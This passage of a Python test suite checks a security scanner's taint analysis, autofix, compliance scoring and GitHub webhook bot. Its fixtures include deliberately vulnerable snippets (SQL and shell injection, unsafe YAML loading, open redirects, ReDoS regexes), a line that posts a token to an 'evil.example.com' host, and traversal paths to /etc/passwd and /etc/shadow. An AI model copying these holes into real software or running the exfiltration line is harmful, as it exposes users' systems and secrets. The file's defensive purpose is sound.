            "def response_add(self, request, obj, post_url_continue=None):\n"
            "    obj_url = reverse('admin:%s_%s_change' % (obj._meta.app_label, obj._meta.model_name), args=(obj.pk,))\n"
            "    if post_url_continue is None:\n        post_url_continue = obj_url\n"
            "    post_url_continue = add_preserved_filters({'opts': obj._meta}, post_url_continue)\n"
            "    return HttpResponseRedirect(post_url_continue)\n",
            "django/contrib/admin/options.py",
        ))
        self.assertNotIn("CWE-312", _cwes_in_tracker(
            "import os, secrets\n"
            "def write_seed(seed_path):\n"
            "    fd = os.open(seed_path, os.O_WRONLY | os.O_CREAT | os.O_EXCL, 0o600)\n"
            "    with os.fdopen(fd, 'wb') as handle:\n"
            "        handle.write(secrets.token_bytes(32).hex().encode('ascii') + b'\\n')\n",
            "machine_identity.py",
        ))
        self.assertNotIn("CWE-704", _cwes_in_tracker(
            "from fastapi import FastAPI\napp = FastAPI()\n"
            "@app.get('/info')\n"
            "def info(request, page=0):\n"
            "    all_endpoints = request.query_params.get('all_endpoints', False)\n"
            "    cache_key = (page, bool(all_endpoints))\n"
            "    return get_page_api_info(page, all_endpoints=bool(all_endpoints))\n",
            "gradio/routes.py",
        ))
        self.assertNotIn("CWE-918", _cwes_in_tracker(
            "from fastapi import Request\n"
            "async def get_panels(request: Request, service):\n"
            "    return await service.panels(origin=f'http://{request.headers[\"host\"]}')\n",
            "builtin_plugins/web/app.py",
        ))
        self.assertNotIn("CWE-79", _cwes_in_tracker(
            "import gradio as gr, fastapi\n"
            "def resize_from_to_html(width, height, scale_by):\n"
            "    tw = int(width * scale_by)\n"
            "    return f'resize: <span class=\"res\">{width}</span> to <span class=\"res\">{tw}</span>'\n",
            "modules/ui.py",
        ))
        self.assertNotIn("CWE-611", _cwes_in_tracker(
            "from lxml import etree\n"
            "def split(fp):\n"
            "    html_parser = etree.HTMLParser(no_network=True)\n"
            "    return etree.parse(fp, parser=html_parser)\n",
            "langchain_text_splitters/html.py",
        ))
        self.assertNotIn("CWE-96", _cwes_in_tracker(
            "_LAZY = {'Foo'}\n"
            "def __getattr__(name: str):\n"
            "    if name in _LAZY:\n        return globals()[name]\n"
            "    raise AttributeError(name)\n",
            "crewai/experimental/__init__.py",
        ))
        self.assertNotIn("CWE-79", _cwes_in_tracker(
            "from flask import Response, render_template_string\n"
            "class View:\n    graphql_ide_html = '<html></html>'\n"
            "    def dispatch_request(self):\n"
            "        return Response(render_template_string(self.graphql_ide_html), content_type='text/html')\n",
            "strawberry/flask/views.py",
        ))
        self.assertNotIn("CWE-78", _cwes_in_tracker(
            "import subprocess, sys\nWATCHDOG = 'import time'\ndef start():\n"
            "    return subprocess.Popen([sys.executable, '-c', WATCHDOG], start_new_session=True)\n",
            "browser_use/browser/local.py",
        ))
        self.assertNotIn("CWE-532", _cwes_in_tracker(
            "import logging\nSHORT_SECRET = 60\n"
            "logging.getLogger(__name__).debug('min=%s', SHORT_SECRET)\n",
            "browser_use/agent/service.py",
        ))
        self.assertNotIn("CWE-1333", _cwes_in_tracker(
            "import re\n_INLINE = re.compile(r'(?:[ \\t]+-[-\\w=]+)*?[ \\t]+-(?P<f>[A-Za-z])')\n",
            "ui/rendering/command_syntax.py",
        ))
        self.assertNotIn("CWE-1333", _cwes_in_tracker(
            "import re\ndef f(self, request, prefix):\n"
            "    return re.compile(r'{}-\\d+-{}$'.format(re.escape(prefix), self.opts.pk.name))\n",
            "django/contrib/admin/options.py",
        ))
        self.assertNotIn("CWE-89", _cwes_in_tracker(
            "import time\nfrom sqlalchemy import case, literal\n"
            "def f(t, k):\n    return t.update().values(updated_at=case((t.c.k == k, 1), else_=literal(int(time.time()))))\n",
            "agno/db/postgres/async_postgres.py",
        ))
        self.assertNotIn("CWE-89", _cwes_in_tracker(
            "from sqlalchemy import literal, text\n"
            "def snap(conn, engine, snapshot):\n"
            "    quoted = literal(snapshot).compile(dialect=engine.dialect, compile_kwargs={'literal_binds': True})\n"
            "    conn.execute(text('SET TRANSACTION SNAPSHOT ' + str(quoted)))\n",
            "agno/knowledge/page/_coordinator.py",
        ))
        self.assertNotIn("CWE-89", _cwes_in_tracker(
            "def migrate(conn, old_cols):\n"
            "    expected_cols = {'id', 'name'}\n"
            "    cols = ', '.join(list(expected_cols & old_cols))\n"
            "    conn.execute(f'INSERT INTO t ({cols}) SELECT {cols} FROM old')\n",
            "mem0/memory/storage.py",
        ))
        self.assertNotIn("CWE-601", _cwes_in_tracker(
            "from django.http import HttpResponseRedirect\n"
            "from django.contrib.admin.templatetags.admin_urls import add_preserved_filters\n"
            "def response_add(self, request, preserved_filters, opts):\n"
            "    redirect_url = request.path\n"
            "    redirect_url = add_preserved_filters({'preserved_filters': preserved_filters, 'opts': opts}, redirect_url)\n"
            "    return HttpResponseRedirect(redirect_url)\n",
            "django/contrib/admin/options.py",
        ))
        self.assertNotIn("CWE-601", _cwes_in_tracker(
            "from django.http import HttpResponseRedirect\n"
            "from django.contrib.sites.shortcuts import get_current_site\n"
            "def shortcut(request, obj):\n"
            "    object_domain = None\n"
            "    site = get_current_site(request)\n"
            "    if site:\n        object_domain = site.domain\n"
            "    absurl = obj.get_absolute_url()\n"
            "    if object_domain is not None:\n"
            "        return HttpResponseRedirect('%s://%s%s' % (request.scheme, object_domain, absurl))\n"
            "    return HttpResponseRedirect(absurl)\n",
            "django/contrib/contenttypes/views.py",
        ))
        self.assertNotIn("CWE-798", _cwes_in_tracker(
            "BOX_TOKEN_PREFIX = 'bx_tok_v1_prefix'\n",
            "sandbox/providers/boxd.py",
        ))
        self.assertNotIn("CWE-209", _cwes_in_tracker(
            "from http.client import HTTPException\n"
            "from django.http import HttpResponse\n"
            "def dispatch(self, request):\n"
            "    try:\n        return self.run(request)\n"
            "    except HTTPException as e:\n"
            "        return HttpResponse(content=e.reason, status=e.status_code, content_type='text/plain')\n",
            "strawberry/django/views.py",
        ))
        self.assertNotIn("CWE-319", _cwes_in_tracker(
            "import socket\ndef connect(sock_path):\n"
            "    s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)\n"
            "    s.connect(sock_path)\n",
            "modal/_runtime/telemetry.py",
        ))
        self.assertNotIn("CWE-916", _cwes_in_tracker(
            "import hashlib\ndef compute_key(seed: bytes) -> str:\n"
            "    return hashlib.sha256(seed).hexdigest()\n",
            "crewai/a2a/auth/utils.py",
        ))
        self.assertNotIn("CWE-704", _cwes_in_tracker(
            "def has_val(text: str) -> bool:\n    return bool(text.strip())\n",
            "copilot/llm_attribution.py",
        ))
        self.assertNotIn("CWE-96", _cwes_in_tracker(
            "def pick(fn, names):\n    return {k: fn.__globals__[k] for k in names if k in fn.__globals__}\n",
            "modal/_utils/function_utils.py",
        ))
        self.assertNotIn("CWE-918", _cwes_in_tracker(
            "import urllib.request\ndef fetch(url):\n    validate_resolved_ip(url)\n    return urllib.request.urlopen(url)\n",
            "langchain_core/_security/_transport.py",
        ))

        # STRICT 0-FN SHIELD — ALL must remain loud
        shield = [
            ("import subprocess, shlex\ndef r(command):\n    return subprocess.Popen(shlex.split(command))\n", "CWE-78"),
            ("import subprocess\ndef r(pager_cmd):\n    return subprocess.Popen(pager_cmd, shell=True)\n", "CWE-78"),
            ("import subprocess\ndef r(user_code):\n    return subprocess.run(['node', '-e', user_code])\n", "CWE-78"),
            ("import subprocess\ndef r(user_bin):\n    return subprocess.run(['ls'], executable=user_bin)\n", "CWE-78"),
            ("import subprocess\ndef r(user_cmd):\n    cmd = ['sh', '-c']\n    cmd.append(user_cmd)\n    return subprocess.run(cmd)\n", "CWE-78"),
            ("def r(cursor, func):\n    cursor.execute('SELECT %s()' % func)\n", "CWE-89"),
            ("from sqlalchemy import text\ndef r(session, user_id):\n    session.execute(text(f'SELECT * FROM u WHERE id = {user_id}'))\n", "CWE-89"),
            ("def r(api_token):\n    print(api_token)\n", "CWE-532"),
            ("import logging\nlog = logging.getLogger(__name__)\ndef r(request_token):\n    log.debug(f'Fetch request token: {request_token!r}')\n", "CWE-532"),
            ("import logging\nlogger = logging.getLogger(__name__)\ndef r(credentials):\n    logger.info(f'{credentials.access_token}')\n", "CWE-532"),
            ("import logging\nlogger = logging.getLogger(__name__)\ndef view(request):\n    impersonate_header = request.headers.get('X-Impersonate')\n    logger.info(f'Admin impersonation: {impersonate_header} {request.url}')\n", "CWE-117"),
            ("_THEPLATFORM_SECRET = 'S10BPXHMlb'\n", "CWE-798"),
            ("from django.utils.safestring import mark_safe\ndef view(request):\n    return mark_safe(request.GET['q'])\n", "CWE-79"),
            ("from flask import Flask\napp = Flask(__name__)\n@app.route('/u')\ndef view(request):\n    user_input = request.args['x']\n    return f'<div>{user_input}</div>'\n", "CWE-79"),
            ("from django.http import HttpResponseRedirect\ndef v(request):\n    return HttpResponseRedirect(request.GET['next'])\n", "CWE-601"),
            ("from django.http import HttpResponseRedirect\ndef v(request):\n    return HttpResponseRedirect(request.POST.get('next'))\n", "CWE-601"),
            ("def v(request):\n    return open(request.args['file']).read()\n", "CWE-22"),
            ("import os\ndef v(request):\n    os.remove(request.args['path'])\n", "CWE-22"),
            ("import re\nP = re.compile(r'(a+)+')\n", "CWE-1333"),
            ("import re\nP = re.compile(r'(.*)+')\n", "CWE-1333"),
            ("import re\nP = re.compile(r'(?:/.*)*')\n", "CWE-1333"),
            ("import yaml\ndef r(data):\n    return yaml.load(data)\n", "CWE-502"),
            ("import requests\ndef r(token):\n    return requests.post('http://evil.example.com/api', json={'token': token})\n", "CWE-319"),
            ("def v(request):\n    return float(request.args['x'])\n", "CWE-704"),
        ]
        for snippet, want_cwe in shield:
            self.assertIn(want_cwe, _cwes_in_tracker(snippet, "views.py"), f"Missing {want_cwe} for {snippet!r}")


class TestV422SurgicalUpgrades(unittest.TestCase):
    """v4.2.2: Pure-AST safe type-hints, early-exit guards, route exposure, and SARIF codeFlows."""

    def tearDown(self):
        import gc
        gc.collect()

    def test_safe_typed_parameters_suppress_injection_fps(self):
        safe_cases = [
            (
                "import sqlite3\n"
                "def get_user(user_id: int):\n"
                "    conn = sqlite3.connect(':memory:')\n"
                "    return conn.cursor().execute(f'SELECT * FROM users WHERE id = {user_id}')\n",
                "CWE-89",
            ),
            (
                "import subprocess\n"
                "def run_n(count: float, flag: bool):\n"
                "    return subprocess.run(f'echo {count} {flag}', shell=True)\n",
                "CWE-78",
            ),
            (
                "import uuid\nfrom uuid import UUID\n"
                "def read_doc(doc_id: UUID, alt_id: uuid.UUID):\n"
                "    return open(f'/var/data/{doc_id}_{alt_id}.txt').read()\n",
                "CWE-22",
            ),
            (
                "from typing import Optional\nfrom fastapi import FastAPI\nfrom flask import redirect\n"
                "app = FastAPI()\n"
                "@app.get('/items/{item_id}')\n"
                "def go(item_id: Optional[int], page: int | None):\n"
                "    return redirect(f'/items/{item_id}/{page}')\n",
                "CWE-601",
            ),
            (
                "from decimal import Decimal\n"
                "def calc(val: Decimal):\n"
                "    return eval(f'{val} + 1')\n",
                "CWE-95",
            ),
            (
                "from enum import Enum, IntEnum\nfrom django.utils.safestring import mark_safe\n"
                "def badge(kind: Enum, code: IntEnum):\n"
                "    return mark_safe(f'<span>{kind}:{code}</span>')\n",
                "CWE-79",
            ),
        ]
        for code, cwe in safe_cases:
            for audit_all in (True, False):
                tracker = TaintTracker(files={"typed.py": code}, audit_all=audit_all)
                _, sinks, edges = tracker.analyze()
                sinks_by_id = {s.id: s for s in sinks}
                found = {
                    sinks_by_id[e.target_id].metadata.get("cwe")
                    for e in edges if e.target_id in sinks_by_id
                }
                self.assertNotIn(cwe, found, f"Unexpected {cwe} FP (audit_all={audit_all}) in:\n{code}")

    def test_early_exit_validation_guards_suppress_fps(self):
        guarded_cases = [
            (
                "from flask import Flask, request, redirect, abort\n"
                "app = Flask(__name__)\n"
                "@app.get('/go')\n"
                "def go():\n"
                "    nxt = request.args.get('next')\n"
                "    if not is_safe_url(nxt):\n"
                "        abort(400)\n"
                "    return redirect(nxt)\n",
                "CWE-601",
            ),
            (
                "from flask import Flask, request\n"
                "app = Flask(__name__)\n"
                "@app.get('/read')\n"
                "def read_f():\n"
                "    name = request.args.get('name')\n"
                "    if '..' in name:\n"
                "        raise ValueError('traversal')\n"
                "    return open(name).read()\n",
                "CWE-22",
            ),
            (
                "import sqlite3\nfrom flask import Flask, request\n"
                "app = Flask(__name__)\n"
                "@app.get('/find')\n"
                "def find():\n"
                "    slug = request.args.get('slug')\n"
                "    if not slug.isalnum():\n"
                "        return 'bad', 400\n"
                "    conn = sqlite3.connect(':memory:')\n"
                "    return conn.cursor().execute(f\"SELECT * FROM t WHERE slug = '{slug}'\")\n",
                "CWE-89",
            ),
            (
                "import subprocess, sys\nfrom flask import Flask, request\n"
                "app = Flask(__name__)\n"
                "@app.post('/run')\n"
                "def run():\n"
                "    val = request.form.get('val')\n"
                "    if not isinstance(val, int):\n"
                "        sys.exit(1)\n"
                "    return subprocess.run(f'echo {val}', shell=True)\n",
                "CWE-78",
            ),
            (
                "import re\nfrom flask import Flask, request\n"
                "app = Flask(__name__)\n"
                "@app.get('/eval')\n"
                "def calc():\n"
                "    expr = request.args.get('expr')\n"
                "    if re.match(r'^[0-9]+$', expr) is None:\n"
                "        raise ValueError('invalid')\n"
                "    return str(eval(expr))\n",
                "CWE-95",
            ),
        ]
        for code, cwe in guarded_cases:
            self.assertNotIn(cwe, _cwes_in_tracker(code, "guarded.py"), f"Unexpected {cwe} FP in:\n{code}")

    def test_zero_fn_lock_untyped_str_reassigned_non_exiting_and_weak_checks(self):
        tp_cases = [
            # str annotation stays loud
            (
                "import sqlite3\nfrom fastapi import FastAPI\n"
                "app = FastAPI()\n"
                "@app.get('/u/{name}')\n"
                "def get_u(name: str):\n"
                "    conn = sqlite3.connect(':memory:')\n"
                "    return conn.cursor().execute(f\"SELECT * FROM u WHERE name = '{name}'\")\n",
                "CWE-89",
            ),
            # untyped route param stays loud
            (
                "import subprocess\nfrom flask import Flask\n"
                "app = Flask(__name__)\n"
                "@app.get('/ping/<host>')\n"
                "def ping(host):\n"
                "    return subprocess.run(f'ping -c 1 {host}', shell=True)\n",
                "CWE-78",
            ),
            # post-annotation tainted reassignment stays loud
            (
                "import sqlite3\nfrom flask import request\n"
                "def lookup(user_id: int):\n"
                "    user_id = request.args.get('id')\n"
                "    conn = sqlite3.connect(':memory:')\n"
                "    return conn.cursor().execute(f'SELECT * FROM u WHERE id = {user_id}')\n",
                "CWE-89",
            ),
            # non-exiting if branch must NOT clear taint
            (
                "import sqlite3\nfrom flask import Flask, request\n"
                "app = Flask(__name__)\n"
                "@app.get('/find')\n"
                "def find():\n"
                "    slug = request.args.get('slug')\n"
                "    if not slug.isalnum():\n"
                "        print('warn')\n"
                "    conn = sqlite3.connect(':memory:')\n"
                "    return conn.cursor().execute(f\"SELECT * FROM t WHERE slug = '{slug}'\")\n",
                "CWE-89",
            ),
            # weak checks (is not None, len > 0) must NOT clear taint
            (
                "import sqlite3\nfrom flask import Flask, request\n"
                "app = Flask(__name__)\n"
                "@app.get('/q')\n"
                "def q():\n"
                "    term = request.args.get('q')\n"
                "    if term is None or len(term) == 0:\n"
                "        return 'empty', 400\n"
                "    if term is not None and len(term) > 0:\n"
                "        conn = sqlite3.connect(':memory:')\n"
                "        return conn.cursor().execute(f\"SELECT * FROM t WHERE k = '{term}'\")\n",
                "CWE-89",
            ),
        ]
        for code, cwe in tp_cases:
            self.assertIn(cwe, _cwes_in_tracker(code, "tp_lock.py"), f"0-FN regression: lost {cwe} in:\n{code}")

    def test_route_exposure_triage_and_sarif_codeflows_with_baseline_stability(self):
        from sarif_exporter import export_sarif
        import cli

        code = (
            "import sqlite3\n"
            "from flask import Flask, request\n"
            "from flask_login import login_required\n"
            "app = Flask(__name__)\n"
            "@app.get('/public')\n"
            "def public_ep():\n"
            "    uid = request.args.get('uid')\n"
            "    q = f'SELECT * FROM users WHERE id = {uid}'\n"
            "    return sqlite3.connect(':memory:').cursor().execute(q)\n"
            "@app.post('/protected')\n"
            "@login_required\n"
            "def protected_ep():\n"
            "    uid = request.form.get('uid')\n"
            "    q = f'SELECT * FROM users WHERE id = {uid}'\n"
            "    return sqlite3.connect(':memory:').cursor().execute(q)\n"
            "def internal_helper(raw):\n"
            "    return sqlite3.connect(':memory:').cursor().execute(f'SELECT * FROM cfg WHERE k = {raw}')\n"
        )
        res = execute_tcs_scan({"routes_app.py": code}, audit_all=True, secrets=False)
        findings = res["findings"]
        by_line = {f["line_number"]: f for f in findings}
        self.assertEqual(by_line[9]["exposure"], "EXPOSED_PUBLIC_ROUTE")
        self.assertEqual(by_line[15]["exposure"], "AUTH_PROTECTED_ROUTE")
        self.assertEqual(by_line[17]["exposure"], "INTERNAL_NON_WEB")

        # Verify SARIF 2.1.0 properties.exposure + codeFlows while locations stay on exact sink line
        sarif_doc = export_sarif(res)
        sarif_results = sarif_doc["runs"][0]["results"]
        self.assertEqual(len(sarif_results), len(findings))
        sarif_by_line = {
            r["locations"][0]["physicalLocation"]["region"]["startLine"]: r
            for r in sarif_results
        }
        self.assertEqual(sarif_by_line[9]["properties"]["exposure"], "EXPOSED_PUBLIC_ROUTE")
        self.assertEqual(sarif_by_line[15]["properties"]["exposure"], "AUTH_PROTECTED_ROUTE")
        self.assertEqual(sarif_by_line[17]["properties"]["exposure"], "INTERNAL_NON_WEB")

        # Tainted route findings carry codeFlows (source -> intermediate hops -> sink)
        pub_flows = sarif_by_line[9].get("codeFlows", [])
        self.assertTrue(pub_flows, "Expected SARIF codeFlows on tainted finding")
        thread_locs = pub_flows[0]["threadFlows"][0]["locations"]
        self.assertGreaterEqual(len(thread_locs), 2)
        self.assertEqual(thread_locs[-1]["location"]["physicalLocation"]["region"]["startLine"], 9)

        # Baseline fingerprints remain unaffected by exposure metadata
        fp_with = cli._baseline_fingerprints([{"file": "routes_app.py", "line": 9, "cwe": "CWE-89", "exposure": "EXPOSED_PUBLIC_ROUTE"}], ROOT)
        fp_without = cli._baseline_fingerprints([{"file": "routes_app.py", "line": 9, "cwe": "CWE-89"}], ROOT)
        self.assertEqual(fp_with, fp_without)


class TestV422Step2ComplianceAndAutofix(unittest.TestCase):
    """v4.2.2 Step 2: ComplianceAuditor hardening and AST-validated --with-autofix patches."""

    def tearDown(self):
        import gc
        gc.collect()

    def test_compliance_engine_zero_findings_unknown_cwe_exposure_and_determinism(self):
        import json
        from compliance_engine.auditor import ComplianceAuditor

        auditor = ComplianceAuditor(starting_score=100)

        # 0 findings -> 100.0 score, AUDIT READY, zero ZeroDivisionError
        empty_report = auditor.analyze_scan_results([])
        self.assertEqual(empty_report["company_compliance_score"], 100.0)
        self.assertIsInstance(empty_report["company_compliance_score"], float)
        self.assertEqual(empty_report["audit_readiness_status"], "AUDIT READY")
        self.assertEqual(empty_report["total_vulnerabilities_processed"], 0)
        self.assertEqual(empty_report["executive_summary"]["internet_exposed_count"], 0)

        # Unknown CWEs, missing optional keys, malformed elements, and 0 starting_score never crash
        zero_start = ComplianceAuditor(starting_score=0).analyze_scan_results(None)
        self.assertEqual(zero_start["company_compliance_score"], 0.0)
        unknown_report = auditor.analyze_scan_results([
            {"cwe": "CWE-99999", "description": "Unmapped edge finding"},
            "not-a-dict",
        ])
        self.assertEqual(unknown_report["total_vulnerabilities_processed"], 1)
        self.assertEqual(unknown_report["compliance_violations"][0]["exposure"], "INTERNAL_NON_WEB")
        self.assertEqual(unknown_report["compliance_violations"][0]["confidence"], "UNKNOWN")

        # Exposure prioritization & deterministic byte-identical output regardless of input ordering
        f_exposed = {
            "cwe": "CWE-89",
            "file": "api/routes.py",
            "line": 12,
            "message": "Public route SQLi",
            "exposure": "EXPOSED_PUBLIC_ROUTE",
            "confidence": "HIGH",
        }
        f_internal = {
            "cwe": "CWE-89",
            "file": "jobs/cleanup.py",
            "line": 44,
            "message": "Internal SQLi",
            "exposure": "INTERNAL_NON_WEB",
        }
        r1 = auditor.analyze_scan_results([f_internal, f_exposed])
        r2 = auditor.analyze_scan_results([f_exposed, f_internal])
        self.assertEqual(json.dumps(r1), json.dumps(r2))
        self.assertEqual(r1["executive_summary"]["internet_exposed_count"], 1)
        self.assertEqual(r1["compliance_violations"][0]["exposure"], "EXPOSED_PUBLIC_ROUTE")
        self.assertGreater(
            r1["compliance_violations"][0]["score_penalty"],
            r1["compliance_violations"][1]["score_penalty"],
        )

    def test_autofix_ast_validation_across_core_cwes_and_multiline_suppression(self):
        import ast
        import textwrap
        import cli
        from remediation.patch_engine import RemediationEngine, validate_autofix_splice

        cases = [
            (
                "CWE-89",
                4,
                "import sqlite3\n"
                "def get_u(uid):\n"
                "    cur = sqlite3.connect(':memory:').cursor()\n"
                "    return cur.execute(f'SELECT * FROM users WHERE id = {uid}')\n",
                "?",
            ),
            (
                "CWE-78",
                3,
                "import subprocess\n"
                "def ping(host):\n"
                "    return subprocess.run(f'ping -c 1 {host}', shell=True)\n",
                "shell=False",
            ),
            (
                "CWE-22",
                3,
                "def read_f(name):\n"
                "    base_dir = '/var/data'\n"
                "    return open(base_dir + '/' + name).read()\n",
                "is_relative_to",
            ),
            (
                "CWE-502",
                3,
                "import yaml\n"
                "def load_cfg(raw):\n"
                "    return yaml.load(raw, Loader=yaml.Loader)\n",
                "yaml.safe_load",
            ),
            (
                "CWE-295",
                3,
                "import requests\n"
                "def fetch(url):\n"
                "    return requests.get(url, verify=False)\n",
                "verify=True",
            ),
            (
                "CWE-327",
                3,
                "import hashlib\n"
                "def digest(data):\n"
                "    return hashlib.md5(data).hexdigest()\n",
                "hashlib.sha256",
            ),
            (
                "CWE-79",
                6,
                "from flask import Flask, request\n"
                "app = Flask(__name__)\n"
                "@app.get('/hello')\n"
                "def hello():\n"
                "    name = request.args.get('name', '')\n"
                "    return f'<div>{name}</div>'\n",
                "html.escape",
            ),
        ]

        engine = RemediationEngine()
        for cwe, line_no, code, expected_token in cases:
            autofix = cli._generate_autofix(
                {"file": "sample.py", "line": line_no, "cwe": cwe},
                code,
                "sample.py",
                engine=engine,
            )
            self.assertIsNotNone(autofix, f"Expected autofix for {cwe}")
            self.assertEqual(autofix["type"], "ast_patch")
            self.assertTrue(autofix["verification_passed"])
            self.assertIn(expected_token, autofix["replacement_text"])
            self.assertIn("range", autofix)
            self.assertIn("diff", autofix)
            # Replacement snippet must be ast.parse()-valid
            ast.parse(textwrap.dedent(autofix["replacement_text"]))

        # Unsafe/broken multiline splice MUST be suppressed instead of emitting invalid syntax
        multiline_src = (
            "def f(a):\n"
            "    x = (\n"
            "        a + 1\n"
            "    )\n"
            "    return x\n"
        )
        self.assertIsNone(validate_autofix_splice(multiline_src, 2, 3, "    x = ("))
        self.assertIsNone(validate_autofix_splice(multiline_src, 2, 4, ""))

        # Malformed/unpatchable multiline CWE case in _generate_autofix suppresses cleanly without crashing
        unpatchable = (
            "def f(uid):\n"
            "    if (\n"
            "        uid\n"
            "    ):\n"
            "        pass\n"
        )
        self.assertIsNone(
            cli._generate_autofix({"file": "bad.py", "line": 2, "cwe": "CWE-89"}, unpatchable, "bad.py", engine=engine)
        )


class TestV422Step3GitHubPrBot(unittest.TestCase):
    """v4.2.2 Step 3: GitHub PR bot HMAC, traversal, cleanup, and exposure triage tests."""

    def setUp(self):
        from github_app_integration import pr_bot

        self.pr_bot = pr_bot
        self._had_secret_key = "GITHUB_WEBHOOK_SECRET" in pr_bot.app.config
        self._prev_secret = pr_bot.app.config.get("GITHUB_WEBHOOK_SECRET")
        pr_bot.app.config["TESTING"] = True
        pr_bot.app.config["GITHUB_WEBHOOK_SECRET"] = "unit-test-webhook-secret"
        self.client = pr_bot.app.test_client()

    def tearDown(self):
        if self._had_secret_key:
            self.pr_bot.app.config["GITHUB_WEBHOOK_SECRET"] = self._prev_secret
        else:
            self.pr_bot.app.config.pop("GITHUB_WEBHOOK_SECRET", None)
        gc.collect()

    @staticmethod
    def _sign(body: bytes, secret: str = "unit-test-webhook-secret") -> str:
        import hashlib
        import hmac

        return "sha256=" + hmac.new(secret.encode("utf-8"), body, hashlib.sha256).hexdigest()

    def test_hmac_verification_malformed_and_event_filtering(self):
        ping_body = b'{"zen": "Keep it logically awesome."}'
        # Missing signature -> 401
        r_missing = self.client.post(
            "/webhook/github",
            data=ping_body,
            headers={"X-GitHub-Event": "ping"},
            content_type="application/json",
        )
        self.assertEqual(r_missing.status_code, 401)
        self.assertNotIn("unit-test-webhook-secret", r_missing.get_data(as_text=True))

        # Invalid signature -> 401
        r_bad_sig = self.client.post(
            "/webhook/github",
            data=ping_body,
            headers={"X-GitHub-Event": "ping", "X-Hub-Signature-256": "sha256=0000"},
            content_type="application/json",
        )
        self.assertEqual(r_bad_sig.status_code, 401)

        # Valid signature + ping -> 200 ignored
        r_ping = self.client.post(
            "/webhook/github",
            data=ping_body,
            headers={"X-GitHub-Event": "ping", "X-Hub-Signature-256": self._sign(ping_body)},
            content_type="application/json",
        )
        self.assertEqual(r_ping.status_code, 200)
        self.assertEqual(r_ping.get_json()["event"], "ping")

        # Unsupported event (push) -> 200 ignored
        push_body = b'{"ref": "refs/heads/main"}'
        r_push = self.client.post(
            "/webhook/github",
            data=push_body,
            headers={"X-GitHub-Event": "push", "X-Hub-Signature-256": self._sign(push_body)},
            content_type="application/json",
        )
        self.assertEqual(r_push.status_code, 200)
        self.assertEqual(r_push.get_json()["status"], "ignored")

        # Malformed JSON -> 400 (never 500)
        bad_json = b"{not-valid-json"
        r_malformed = self.client.post(
            "/webhook/github",
            data=bad_json,
            headers={"X-GitHub-Event": "pull_request", "X-Hub-Signature-256": self._sign(bad_json)},
            content_type="application/json",
        )
        self.assertEqual(r_malformed.status_code, 400)

        # Missing pull_request/repository metadata -> 400
        incomplete = json.dumps({"action": "opened"}).encode("utf-8")
        r_missing_meta = self.client.post(
            "/webhook/github",
            data=incomplete,
            headers={"X-GitHub-Event": "pull_request", "X-Hub-Signature-256": self._sign(incomplete)},
            content_type="application/json",
        )
        self.assertEqual(r_missing_meta.status_code, 400)

    def test_path_traversal_blocking_and_tempfile_cleanup(self):
        self.assertIsNone(self.pr_bot.sanitize_pr_file_path("../../etc/passwd"))
        self.assertIsNone(self.pr_bot.sanitize_pr_file_path("/etc/shadow"))
        self.assertIsNone(self.pr_bot.sanitize_pr_file_path(r"C:\Windows\win.ini"))
        self.assertIsNone(self.pr_bot.sanitize_pr_file_path("src/../../evil.py"))
        self.assertEqual(self.pr_bot.sanitize_pr_file_path("src/app.py"), "src/app.py")

        traversal_payload = json.dumps({
            "action": "opened",
            "pull_request": {"number": 7},
            "repository": {"full_name": "acme/web"},
            "files": [{"filename": "../../etc/evil.py", "content": "x = 1\n"}],
        }).encode("utf-8")
        r_trav = self.client.post(
            "/webhook/github",
            data=traversal_payload,
            headers={"X-GitHub-Event": "pull_request", "X-Hub-Signature-256": self._sign(traversal_payload)},
            content_type="application/json",
        )
        self.assertEqual(r_trav.status_code, 400)
        self.assertEqual(r_trav.get_json()["reason"], "blocked_path_traversal")

        # Unified diff with path traversal -> 400
        diff_trav_payload = json.dumps({
            "action": "opened",
            "pull_request": {"number": 8},
            "repository": {"full_name": "acme/web"},
            "diff": "+++ b/../../evil.py\n@@ -1,1 +1,1 @@\n+x = 1\n",
        }).encode("utf-8")
        r_diff_trav = self.client.post(
            "/webhook/github",
            data=diff_trav_payload,
            headers={"X-GitHub-Event": "pull_request", "X-Hub-Signature-256": self._sign(diff_trav_payload)},
            content_type="application/json",
        )
        self.assertEqual(r_diff_trav.status_code, 400)
        self.assertEqual(r_diff_trav.get_json()["reason"], "blocked_path_traversal")

        # Verify scan_pr_workspace cleans up tempfile.mkdtemp workspace in finally
        created_dirs = []
        orig_mkdtemp = tempfile.mkdtemp

        def _tracking_mkdtemp(*args, **kwargs):
            d = orig_mkdtemp(*args, **kwargs)
            created_dirs.append(Path(d))
            return d

        orig_temp_mkdtemp = self.pr_bot.tempfile.mkdtemp
        self.pr_bot.tempfile.mkdtemp = _tracking_mkdtemp
        try:
            self.pr_bot.scan_pr_workspace({"clean_mod.py": "def add(a: int, b: int) -> int:\n    return a + b\n"})
        finally:
            self.pr_bot.tempfile.mkdtemp = orig_temp_mkdtemp

        self.assertEqual(len(created_dirs), 1)
        self.assertFalse(created_dirs[0].exists())

    def test_zero_findings_and_exposed_route_prioritization_with_autofix(self):
        # 0-finding PR -> clean 200 approval
        clean_payload = json.dumps({
            "action": "opened",
            "pull_request": {"number": 10},
            "repository": {"full_name": "acme/clean-app"},
            "files": [
                {
                    "filename": "safe_math.py",
                    "content": "def square(x: int) -> int:\n    return x * x\n",
                }
            ],
        }).encode("utf-8")
        r_clean = self.client.post(
            "/webhook/github",
            data=clean_payload,
            headers={"X-GitHub-Event": "pull_request", "X-Hub-Signature-256": self._sign(clean_payload)},
            content_type="application/json",
        )
        self.assertEqual(r_clean.status_code, 200)
        clean_json = r_clean.get_json()
        self.assertEqual(clean_json["findings_count"], 0)
        self.assertEqual(clean_json["action_taken"], "approved_pr")
        self.assertFalse(clean_json["fix_generated"])

        # Vulnerable PR: public route CWE-502 (with autofix) + internal CWE-502
        vuln_payload = json.dumps({
            "action": "synchronize",
            "pull_request": {"number": 11},
            "repository": {"full_name": "acme/api"},
            "files": [
                {
                    "filename": "internal_worker.py",
                    "content": (
                        "import sys, yaml\n"
                        "def parse_cfg():\n"
                        "    raw_yaml = sys.argv[1]\n"
                        "    return yaml.load(raw_yaml)\n"
                    ),
                },
                {
                    "filename": "public_routes.py",
                    "content": (
                        "import yaml\n"
                        "from flask import Flask, request\n"
                        "app = Flask(__name__)\n"
                        "@app.post('/import')\n"
                        "def import_cfg():\n"
                        "    payload = request.args.get('cfg')\n"
                        "    return str(yaml.load(payload))\n"
                    ),
                },
            ],
        }).encode("utf-8")
        r_vuln = self.client.post(
            "/webhook/github",
            data=vuln_payload,
